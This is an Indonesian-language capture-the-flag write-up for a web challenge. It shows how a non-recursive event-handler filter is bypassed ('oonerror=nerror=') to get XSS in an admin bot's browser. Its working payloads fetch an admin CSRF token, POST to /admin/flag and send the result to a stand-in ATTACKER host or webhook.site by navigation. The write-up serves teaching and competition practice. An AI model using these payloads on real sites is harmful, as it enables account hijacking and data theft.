# Web Kantor — Writeup (analisis dari nol)

## 1. Pemetaan aplikasi

Endpoint yang terlihat:

- `/` dan `/view?rule=...` — catatan dirender di sisi klien.
- `/report` — kirim URL catatan; dikunjungi **admin bot** (punya cookie sesi).
- `/admin/dashboard`, `/admin/flag` — area admin.

Buka source `/view` (lihat `<script>`-nya). Parameter `rule` dimasukkan ke
`innerHTML` **melalui Trusted Types policy** `notePolicy`:

```
decodeEntities(input)                    # &lt; &gt; &#x.. didecode dulu
  .replace(/<\s*script/gi,'')
  .replace(/<\s*\/\s*script\s*>/gi,'')
  .replace(/iframe/gi,'')
  .replace(/srcdoc/gi,'')
  .replace(/javascript:/gi,'')
  .replace(/on\w+\s*=/gi,'')             # <-- kunci
```

Header respons `/view`:

```
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline';
  connect-src 'self'; frame-src 'none'; require-trusted-types-for 'script';
  trusted-types notePolicy; ...
```

Kesimpulan awal:
- `require-trusted-types-for 'script'` → semua penulisan `innerHTML` wajib lewat policy → tidak bisa bikin policy sendiri (`trusted-types notePolicy`).
- `frame-src 'none'` + strip `iframe`/`srcdoc` → jalur iframe mati.
- Decode entity di depan → penyelundupan `&lt;script&gt;` mati.
- `connect-src 'self'` → tidak bisa kirim data ke luar via fetch/XHR/img.

## 2. Mendapatkan eksekusi kode

`innerHTML` tidak menjalankan `<script>`. Jadi butuh event handler. Tapi
`on\w+\s*=` dihapus. Perhatikan: penghapusan dilakukan **sekali** (tidak
rekursif) dan regexnya **greedy**. Uji manual:

```
input : oonerror=nerror="X"
regex `on\w+=` cocok pertama di "onerror=" (index 1..8), dibuang.
sisa  : "o" + "nerror=\"X\""  =  onerror="X"
```

Token event handler **terangkai kembali** setelah difilter. Pakai `<img>`
supaya tidak menyentuh token terlarang lain.

**Probe (Stage 1)** — buktikan eksekusi tanpa menyentuh flag:

```html
<img src=x oonerror=nerror="location='https://ATTACKER/?stage1=code-exec'">
```

Kirim URL `/view?rule=<probe>` ke `/report`. Kalau ATTACKER menerima hit
`/?stage1=code-exec`, XSS terbukti jalan di browser bot.

> Kenapa exfil pakai `location=` bukan `fetch`? Karena `connect-src 'self'`.
> Navigasi tidak dibatasi CSP itu, jadi jadi satu-satunya kanal keluar.

## 3. Menuju flag

`/admin/flag` dicoba:
- `GET` → 405 (hanya POST).
- `POST` tanpa apa-apa → `Bad CSRF token`.

Berarti butuh `csrf`. Cari sumbernya: `/admin/dashboard` menampilkan
`csrf=<hex>`, tapi 403 kalau bukan admin. Cookie `admin_session` **httpOnly**
(tidak bisa `document.cookie`). Namun kode kita berjalan **di dalam browser
bot yang memang admin**, dan `fetch` same-origin otomatis membawa cookie.

Rangkaiannya:

1. `fetch('/admin/dashboard')` → ambil `csrf` dengan regex `/csrf=([a-f0-9]+)/`.
2. `POST /admin/flag` body `csrf=<hex>` → dapat teks flag.
3. Exfil flag via navigasi ke ATTACKER.

## 4. Payload akhir (Stage 2+3)

```html
<img src=x oonerror=nerror="fetch('/admin/dashboard',{credentials:'include'}).then(r=>r.text()).then(d=>{var c=d.match(/csrf=([a-f0-9]+)/)[1];fetch('/admin/flag',{method:'POST',credentials:'include',headers:{'content-type':'application/x-www-form-urlencoded'},body:'csrf='+c}).then(r=>r.text()).then(f=>{location='https://ATTACKER/?f='+encodeURIComponent(f)})})">
```

Catatan penulisan payload:
- Tidak boleh mengandung `<script`, `iframe`, `srcdoc`, `javascript:`, atau
  pola `on\w+=` lain (akan ikut terhapus). Payload di atas sudah bersih.
- `eval`/`Function` tidak dipakai karena diblok Trusted Types; cukup JS biasa
  di dalam handler.

## 5. Menjalankan

```bash
python listener.py 0.0.0.0 8000                       # penampung lokal
python solve.py http://TARGET https://ATTACKER probe  # buktikan XSS
python solve.py http://TARGET https://ATTACKER        # ambil flag
```

- Lokal (challenge di container): ATTACKER = `http://host.docker.internal:8000` + `listener.py`.
- Public: ATTACKER = URL `webhook.site`; flag muncul di sana sebagai `/?f=ITFest26{...}`.
```
